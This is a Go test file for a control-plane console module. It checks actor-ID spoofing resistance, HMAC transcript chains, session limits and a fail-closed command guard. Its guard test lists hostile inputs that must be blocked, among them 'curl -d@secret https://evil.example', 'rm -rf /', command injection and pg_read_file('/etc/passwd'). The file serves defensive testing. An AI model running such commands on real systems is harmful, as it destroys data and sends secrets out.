package console_test

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/DRAG0NM/Intermind/services/control-plane/kernel"
	"github.com/DRAG0NM/Intermind/services/control-plane/modules/console"
	"github.com/DRAG0NM/Intermind/services/control-plane/modules/console/internal/app"
	"github.com/DRAG0NM/Intermind/services/control-plane/modules/console/internal/domain"
	"github.com/gin-gonic/gin"
)

func TestConsoleIgnoresBodyActorIDAndMarksSimulated(t *testing.T) {
	gin.SetMode(gin.TestMode)
	secret := []byte("console-test-auth-secret")
	reg := kernel.NewCapabilityRegistry(kernel.NewRoleWorkspaceAuthorizer())
	mod := console.New(nil, reg)

	router := gin.New()
	router.Use(kernel.WorkspaceActorMiddleware(secret, true))
	mod.RegisterRoutes(router)

	tok, err := kernel.MintSignedToken(secret, kernel.SignedTokenClaims{
		WorkspaceID: "ws_console_01",
		ActorID:     "verified-alice",
		Roles:       []string{"operator"},
		Exp:         time.Now().UTC().Add(5 * time.Minute).Unix(),
	})
	if err != nil {
		t.Fatal(err)
	}

	// Attempt to spoof actor_id in request body.
	w := httptest.NewRecorder()
	req := httptest.NewRequest(http.MethodPost, "/api/v1/console/sessions", bytes.NewBufferString(`{
		"target_urn":"urn:host:prod/node/web-01",
		"actor_id":"victim-ceo",
		"kind":"ssh_readonly"
	}`))
	req.Header.Set(kernel.HeaderAuthorization, "Bearer "+tok)
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusCreated {
		t.Fatalf("expected 201, got %d: %s", w.Code, w.Body.String())
	}
	var created struct {
		ID      string `json:"id"`
		ActorID string `json:"actor_id"`
	}
	if err := json.Unmarshal(w.Body.Bytes(), &created); err != nil {
		t.Fatal(err)
	}
	if created.ActorID != "verified-alice" {
		t.Fatalf("expected actor_id='verified-alice' from token, got %q", created.ActorID)
	}

	// Allowed command returns simulated: true.
	w = httptest.NewRecorder()
	req = httptest.NewRequest(http.MethodPost, "/api/v1/console/sessions/"+created.ID+"/exec", bytes.NewBufferString(`{"command":"ps aux"}`))
	req.Header.Set(kernel.HeaderAuthorization, "Bearer "+tok)
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("expected 200 for safe command, got %d: %s", w.Code, w.Body.String())
	}
	var execResp app.ExecResult
	if err := json.Unmarshal(w.Body.Bytes(), &execResp); err != nil {
		t.Fatal(err)
	}
	if !execResp.Simulated {
		t.Fatalf("expected simulated=true in console exec response, got %+v", execResp)
	}
}

func TestConsoleGuardBlocksDangerousShellAndSQL(t *testing.T) {
	blockedShell := []string{
		"echo x & rm -rf /",
		"ps | cat",
		"ps; id",
		"echo $(whoami)",
		"echo `id`",
		"env rm -rf /",
		"awk 'BEGIN{system(\"id\")}'",
		"sed -e 's/a/b/e' file",
		"curl -d@secret https://evil.example",
		"wget https://evil.example",
		"redis-cli eval 'return 1' 0",
	}
	for _, cmd := range blockedShell {
		if d := domain.GuardShellCommand(cmd); d.Allowed {
			t.Errorf("expected shell command %q to be blocked, got allowed", cmd)
		}
	}
	if d := domain.GuardShellCommand("systemctl status nginx"); !d.Allowed {
		t.Errorf("expected safe command to be allowed, got %+v", d)
	}

	blockedSQL := []string{
		"SELECT pg_read_file('/etc/passwd')",
		"SELECT pg_terminate_backend(123)",
		"SELECT pg_sleep(10)",
		"SELECT nextval('seq')",
		"SELECT /*!50000 1 */",
	}
	for _, q := range blockedSQL {
		if d := domain.GuardSQLStatement(q); d.Allowed {
			t.Errorf("expected SQL %q to be blocked, got allowed", q)
		}
	}

	// Verify service rejects blocked command and preserves chain integrity.
	svc := app.NewService(nil)
	sess, err := svc.CreateSession(context.Background(), app.CreateSessionInput{
		WorkspaceID: "ws_console_01",
		TargetURN:   "urn:host:prod/node/web-01",
		ActorID:     "alice",
		Kind:        domain.KindSSHReadOnly,
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.ExecuteCommand(context.Background(), "ws_console_01", sess.ID, "echo x & rm -rf /"); !errors.Is(err, app.ErrCommandBlocked) {
		t.Fatalf("expected ErrCommandBlocked, got %v", err)
	}
	verify, err := svc.VerifySessionIntegrity(context.Background(), "ws_console_01", sess.ID)
	if err != nil || !verify.Valid {
		t.Fatalf("expected valid hash chain, got %+v err=%v", verify, err)
	}
}

func TestConsoleKeyedHMACChainRejectsTamperingAndTruncation(t *testing.T) {
	ctx := context.Background()
	key := []byte("console-hmac-chain-secret-32byte")
	svc := app.NewService(nil).WithChainKey(key)

	sess, err := svc.CreateSession(ctx, app.CreateSessionInput{
		WorkspaceID: "ws_hmac_01",
		TargetURN:   "urn:host:prod/node/web-01",
		ActorID:     "alice",
		Kind:        domain.KindSSHReadOnly,
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.ExecuteCommand(ctx, "ws_hmac_01", sess.ID, "ps aux"); err != nil {
		t.Fatal(err)
	}
	loaded, err := svc.GetSession(ctx, "ws_hmac_01", sess.ID)
	if err != nil {
		t.Fatal(err)
	}
	if ok, reason := loaded.VerifyKeyedTranscriptChain(key); !ok {
		t.Fatalf("expected keyed HMAC chain to verify, got %q", reason)
	}

	// Wrong secret fails verification.
	if ok, _ := loaded.VerifyKeyedTranscriptChain([]byte("wrong-hmac-secret")); ok {
		t.Fatal("expected verification to fail with wrong HMAC key")
	}

	// Tampered content fails verification.
	tampered := loaded
	tampered.Entries = append([]domain.TranscriptEntry(nil), loaded.Entries...)
	tampered.Entries[0].Content = "rm -rf /"
	if ok, _ := tampered.VerifyKeyedTranscriptChain(key); ok {
		t.Fatal("expected tampered entry content to fail keyed HMAC verification")
	}

	// Truncating entries and recomputing unkeyed SHA-256 chain fails keyed HMAC verification.
	forged := loaded
	forged.Entries = nil
	forged.TranscriptHash = domain.GenesisHash(forged.ID, forged.WorkspaceID, forged.TargetURN, forged.Kind)
	forged.AppendEntry("input", "ps aux", time.Now().UTC())
	if ok, _ := forged.VerifyKeyedTranscriptChain(key); ok {
		t.Fatal("expected attacker-recomputed unkeyed SHA-256 chain to fail keyed HMAC verification")
	}
}

func TestConsoleBoundedInMemorySessionsEvictsOldest(t *testing.T) {
	ctx := context.Background()
	svc := app.NewService(nil).WithMaxInMemorySessions(3)
	ids := make([]string, 0, 5)
	for i := 0; i < 5; i++ {
		s, err := svc.CreateSession(ctx, app.CreateSessionInput{
			WorkspaceID: "ws_bound_console",
			TargetURN:   "urn:host:prod/node/web-01",
			ActorID:     "alice",
			Kind:        domain.KindSSHReadOnly,
		})
		if err != nil {
			t.Fatal(err)
		}
		ids = append(ids, s.ID)
	}
	list, err := svc.ListSessions(ctx, "ws_bound_console")
	if err != nil {
		t.Fatal(err)
	}
	if len(list) != 3 {
		t.Fatalf("expected bounded in-memory session count 3, got %d", len(list))
	}
	if _, err := svc.GetSession(ctx, "ws_bound_console", ids[0]); !errors.Is(err, app.ErrSessionNotFound) {
		t.Fatalf("expected oldest session %q to be evicted, got err=%v", ids[0], err)
	}
	if _, err := svc.GetSession(ctx, "ws_bound_console", ids[4]); err != nil {
		t.Fatalf("expected newest session %q to remain, got err=%v", ids[4], err)
	}
}

func TestConsoleConcurrentExecPreservesAllTranscriptEntries(t *testing.T) {
	ctx := context.Background()
	key := []byte("console-concurrent-hmac-key-32by")
	svc := app.NewService(nil).WithChainKey(key)

	sess, err := svc.CreateSession(ctx, app.CreateSessionInput{
		WorkspaceID: "ws_conc_console",
		TargetURN:   "urn:host:prod/node/web-01",
		ActorID:     "alice",
		Kind:        domain.KindSSHReadOnly,
	})
	if err != nil {
		t.Fatal(err)
	}

	const workers = 20
	var wg sync.WaitGroup
	start := make(chan struct{})
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func(idx int) {
			defer wg.Done()
			<-start
			if _, err := svc.ExecuteCommand(ctx, "ws_conc_console", sess.ID, fmt.Sprintf("echo item-%d", idx)); err != nil {
				t.Errorf("concurrent exec %d failed: %v", idx, err)
			}
		}(i)
	}
	close(start)
	wg.Wait()

	verify, err := svc.VerifySessionIntegrity(ctx, "ws_conc_console", sess.ID)
	if err != nil {
		t.Fatalf("VerifySessionIntegrity failed: %v", err)
	}
	if !verify.Valid || verify.EntryCount != workers*2 {
		t.Fatalf("expected valid chain with %d entries (zero lost updates), got %+v", workers*2, verify)
	}
}

type stubGuardClient struct {
	shellCalls atomic.Int32
	sqlCalls   atomic.Int32
	shellFn    func(ctx context.Context, cmd string) (kernel.GuardDecision, error)
	sqlFn      func(ctx context.Context, q string) (kernel.GuardDecision, error)
}

func (g *stubGuardClient) CheckShell(ctx context.Context, cmd string) (kernel.GuardDecision, error) {
	g.shellCalls.Add(1)
	if g.shellFn != nil {
		return g.shellFn(ctx, cmd)
	}
	return kernel.GuardDecision{Allowed: true}, nil
}

func (g *stubGuardClient) CheckSQL(ctx context.Context, q string) (kernel.GuardDecision, error) {
	g.sqlCalls.Add(1)
	if g.sqlFn != nil {
		return g.sqlFn(ctx, q)
	}
	return kernel.GuardDecision{Allowed: true}, nil
}

func (g *stubGuardClient) Redact(_ context.Context, text string) (string, error) {
	return text, nil
}

func TestConsoleCommandLengthAndBlockedSnippetUTF8Truncation(t *testing.T) {
	gin.SetMode(gin.TestMode)
	ctx := context.Background()
	secret := []byte("console-cap-test-auth-secret-32b")
	guard := &stubGuardClient{}
	reg := kernel.NewCapabilityRegistry(kernel.NewRoleWorkspaceAuthorizer())
	mod := console.New(nil, reg).WithGuard(guard)

	router := gin.New()
	router.Use(kernel.WorkspaceActorMiddleware(secret, true))
	mod.RegisterRoutes(router)

	tok, err := kernel.MintSignedToken(secret, kernel.SignedTokenClaims{
		WorkspaceID: "ws_console_cap",
		ActorID:     "alice",
		Roles:       []string{"operator"},
		Exp:         time.Now().UTC().Add(5 * time.Minute).Unix(),
	})
	if err != nil {
		t.Fatal(err)
	}

	w := httptest.NewRecorder()
	req := httptest.NewRequest(http.MethodPost, "/api/v1/console/sessions", bytes.NewBufferString(`{
		"target_urn":"urn:host:prod/node/web-01",
		"kind":"ssh_readonly"
	}`))
	req.Header.Set(kernel.HeaderAuthorization, "Bearer "+tok)
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusCreated {
		t.Fatalf("create session failed: %d %s", w.Code, w.Body.String())
	}
	var created struct {
		ID string `json:"id"`
	}
	if err := json.Unmarshal(w.Body.Bytes(), &created); err != nil {
		t.Fatal(err)
	}

	oversized := "echo " + strings.Repeat("a", app.MaxCommandBytes)
	body, _ := json.Marshal(map[string]string{"command": oversized})
	w = httptest.NewRecorder()
	req = httptest.NewRequest(http.MethodPost, "/api/v1/console/sessions/"+created.ID+"/exec", bytes.NewReader(body))
	req.Header.Set(kernel.HeaderAuthorization, "Bearer "+tok)
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusRequestEntityTooLarge {
		t.Fatalf("expected 413 for oversized command, got %d: %s", w.Code, w.Body.String())
	}
	if guard.shellCalls.Load() != 0 {
		t.Fatalf("expected guard not to be called for oversized command, got %d calls", guard.shellCalls.Load())
	}

	// Verify service-level sentinel error and UTF-8 blocked snippet truncation.
	key := []byte("console-utf8-trunc-hmac-key-32by")
	svc := app.NewService(nil).WithChainKey(key).WithGuard(guard)
	sess, err := svc.CreateSession(ctx, app.CreateSessionInput{
		WorkspaceID: "ws_console_cap",
		TargetURN:   "urn:host:prod/node/web-01",
		ActorID:     "alice",
		Kind:        domain.KindSSHReadOnly,
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.ExecuteCommand(ctx, "ws_console_cap", sess.ID, oversized); !errors.Is(err, app.ErrCommandTooLarge) {
		t.Fatalf("expected ErrCommandTooLarge, got %v", err)
	}
	if guard.shellCalls.Load() != 0 {
		t.Fatalf("expected guard not to be called on service-level oversized command, got %d calls", guard.shellCalls.Load())
	}

	// Multi-byte UTF-8 blocked command (3-byte runes) exceeding MaxBlockedSnippetBytes.
	blockedMultiByte := "rm -rf " + strings.Repeat("界", 300)
	if _, err := svc.ExecuteCommand(ctx, "ws_console_cap", sess.ID, blockedMultiByte); !errors.Is(err, app.ErrCommandBlocked) {
		t.Fatalf("expected ErrCommandBlocked, got %v", err)
	}
	loaded, err := svc.GetSession(ctx, "ws_console_cap", sess.ID)
	if err != nil {
		t.Fatal(err)
	}
	if len(loaded.Entries) != 1 {
		t.Fatalf("expected 1 blocked entry, got %d", len(loaded.Entries))
	}
	content := loaded.Entries[0].Content
	if !utf8.ValidString(content) {
		t.Fatalf("expected valid UTF-8 in truncated blocked transcript entry")
	}
	snippet, _, found := strings.Cut(content, " [reason=")
	if !found {
		t.Fatalf("expected [reason=...] suffix in blocked entry, got %q", content)
	}
	if len(snippet) > app.MaxBlockedSnippetBytes {
		t.Fatalf("expected blocked snippet <= %d bytes, got %d", app.MaxBlockedSnippetBytes, len(snippet))
	}
	if ok, reason := loaded.VerifyKeyedTranscriptChain(key); !ok {
		t.Fatalf("expected intact HMAC chain after truncated blocked entry, got %q", reason)
	}
}

func TestConsoleTranscriptEntryCapReturns422AndKeepsHMACChainIntact(t *testing.T) {
	gin.SetMode(gin.TestMode)
	ctx := context.Background()
	key := []byte("console-transcript-cap-hmac-32by")
	secret := []byte("console-transcript-cap-auth-32by")

	reg := kernel.NewCapabilityRegistry(kernel.NewRoleWorkspaceAuthorizer())
	mod := console.New(nil, reg).WithChainKey(key)

	router := gin.New()
	router.Use(kernel.WorkspaceActorMiddleware(secret, true))
	mod.RegisterRoutes(router)

	tok, err := kernel.MintSignedToken(secret, kernel.SignedTokenClaims{
		WorkspaceID: "ws_console_limit",
		ActorID:     "alice",
		Roles:       []string{"operator"},
		Exp:         time.Now().UTC().Add(5 * time.Minute).Unix(),
	})
	if err != nil {
		t.Fatal(err)
	}

	w := httptest.NewRecorder()
	req := httptest.NewRequest(http.MethodPost, "/api/v1/console/sessions", bytes.NewBufferString(`{
		"target_urn":"urn:host:prod/node/web-01",
		"kind":"ssh_readonly"
	}`))
	req.Header.Set(kernel.HeaderAuthorization, "Bearer "+tok)
	req.Header.Set("Content-Type", "application/json")
	router.ServeHTTP(w, req)
	if w.Code != http.StatusCreated {
		t.Fatalf("create session failed: %d %s", w.Code, w.Body.String())
	}
	var created struct {
		ID string `json:"id"`
	}
	if err := json.Unmarshal(w.Body.Bytes(), &created); err != nil {
		t.Fatal(err)
	}

	execHTTP := func(cmd string) *httptest.ResponseRecorder {
		body, _ := json.Marshal(map[string]string{"command": cmd})
		rec := httptest.NewRecorder()
		r := httptest.NewRequest(http.MethodPost, "/api/v1/console/sessions/"+created.ID+"/exec", bytes.NewReader(body))
		r.Header.Set(kernel.HeaderAuthorization, "Bearer "+tok)
		r.Header.Set("Content-Type", "application/json")
		router.ServeHTTP(rec, r)
		return rec
	}

	// Fill to 498 entries via 249 allowed commands (2 entries each).
	for i := 0; i < (app.MaxTranscriptEntries/2)-1; i++ {
		if rec := execHTTP("pwd"); rec.Code != http.StatusOK {
			t.Fatalf("exec %d failed: %d %s", i, rec.Code, rec.Body.String())
		}
	}
	// Add 1 blocked command -> 499 entries.
	if rec := execHTTP("rm -rf /tmp/x"); rec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 for blocked command at 498 entries, got %d: %s", rec.Code, rec.Body.String())
	}
	// Allowed command needs 2 entries (499+2 > 500) -> HTTP 422.
	if rec := execHTTP("pwd"); rec.Code != http.StatusUnprocessableEntity {
		t.Fatalf("expected 422 for allowed command at 499 entries, got %d: %s", rec.Code, rec.Body.String())
	}
	// 1 more blocked command fits (499 -> 500).
	if rec := execHTTP("rm -rf /tmp/y"); rec.Code != http.StatusForbidden {
		t.Fatalf("expected 403 for blocked command at 499 entries, got %d: %s", rec.Code, rec.Body.String())
	}
	// Now at 500 entries: both blocked and allowed commands MUST return 422.
	if rec := execHTTP("rm -rf /tmp/z"); rec.Code != http.StatusUnprocessableEntity {
		t.Fatalf("expected 422 for blocked command at 500 entries, got %d: %s", rec.Code, rec.Body.String())
	}
	if rec := execHTTP("pwd"); rec.Code != http.StatusUnprocessableEntity {
		t.Fatalf("expected 422 for allowed command at 500 entries, got %d: %s", rec.Code, rec.Body.String())
	}

	// HMAC chain must remain intact with exactly MaxTranscriptEntries entries.
	w = httptest.NewRecorder()
	req = httptest.NewRequest(http.MethodGet, "/api/v1/console/sessions/"+created.ID+"/verify", nil)
	req.Header.Set(kernel.HeaderAuthorization, "Bearer "+tok)
	router.ServeHTTP(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("verify failed: %d %s", w.Code, w.Body.String())
	}
	var verify app.VerifyResult
	if err := json.Unmarshal(w.Body.Bytes(), &verify); err != nil {
		t.Fatal(err)
	}
	if !verify.Valid || verify.EntryCount != app.MaxTranscriptEntries {
		t.Fatalf("expected valid HMAC chain with %d entries, got %+v", app.MaxTranscriptEntries, verify)
	}

	// Service-level ErrTranscriptLimitExceeded check.
	svc := app.NewService(nil).WithChainKey(key)
	sess, err := svc.CreateSession(ctx, app.CreateSessionInput{
		WorkspaceID: "ws_console_limit",
		TargetURN:   "urn:host:prod/node/web-02",
		ActorID:     "alice",
		Kind:        domain.KindSSHReadOnly,
	})
	if err != nil {
		t.Fatal(err)
	}
	for i := 0; i < app.MaxTranscriptEntries/2; i++ {
		if _, err := svc.ExecuteCommand(ctx, "ws_console_limit", sess.ID, "pwd"); err != nil {
			t.Fatalf("service exec %d failed: %v", i, err)
		}
	}
	if _, err := svc.ExecuteCommand(ctx, "ws_console_limit", sess.ID, "pwd"); !errors.Is(err, app.ErrTranscriptLimitExceeded) {
		t.Fatalf("expected ErrTranscriptLimitExceeded, got %v", err)
	}
}

func TestConsoleGuardFailClosed(t *testing.T) {
	ctx := context.Background()
	errGuard := &stubGuardClient{
		shellFn: func(_ context.Context, _ string) (kernel.GuardDecision, error) {
			return kernel.GuardDecision{}, errors.New("guard daemon unavailable")
		},
	}
	svc := app.NewService(nil).WithGuard(errGuard)
	sess, err := svc.CreateSession(ctx, app.CreateSessionInput{
		WorkspaceID: "ws_guard_fc",
		TargetURN:   "urn:host:prod/node/web-01",
		ActorID:     "alice",
		Kind:        domain.KindSSHReadOnly,
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svc.ExecuteCommand(ctx, "ws_guard_fc", sess.ID, "ps aux"); !errors.Is(err, app.ErrCommandBlocked) {
		t.Fatalf("expected fail-closed ErrCommandBlocked when guard errors, got %v", err)
	}

	denyGuard := &stubGuardClient{
		sqlFn: func(_ context.Context, _ string) (kernel.GuardDecision, error) {
			return kernel.GuardDecision{Allowed: false, Reason: "policy denied"}, nil
		},
	}
	svcSQL := app.NewService(nil).WithGuard(denyGuard)
	sqlSess, err := svcSQL.CreateSession(ctx, app.CreateSessionInput{
		WorkspaceID: "ws_guard_fc",
		TargetURN:   "urn:db:prod/pg/main",
		ActorID:     "alice",
		Kind:        domain.KindSQLWorkbench,
	})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := svcSQL.ExecuteCommand(ctx, "ws_guard_fc", sqlSess.ID, "SELECT 1"); !errors.Is(err, app.ErrCommandBlocked) {
		t.Fatalf("expected ErrCommandBlocked when guard denies SQL, got %v", err)
	}
}

func TestConsoleChainKeyRequiredInProductionAndProdAlias(t *testing.T) {
	for _, envVal := range []string{"production", "prod", " PROD "} {
		if _, err := app.NewServiceWithEnv(nil, func(k string) string {
			if k == kernel.IntermindEnvVar {
				return envVal
			}
			return ""
		}); !errors.Is(err, app.ErrChainKeyMissing) {
			t.Fatalf("expected ErrChainKeyMissing for INTERMIND_ENV=%q, got %v", envVal, err)
		}
	}
	// Non-production permits ephemeral key fallback.
	if _, err := app.NewServiceWithEnv(nil, func(k string) string {
		if k == kernel.IntermindEnvVar {
			return "development"
		}
		return ""
	}); err != nil {
		t.Fatalf("expected development env to allow ephemeral chain key, got %v", err)
	}
}
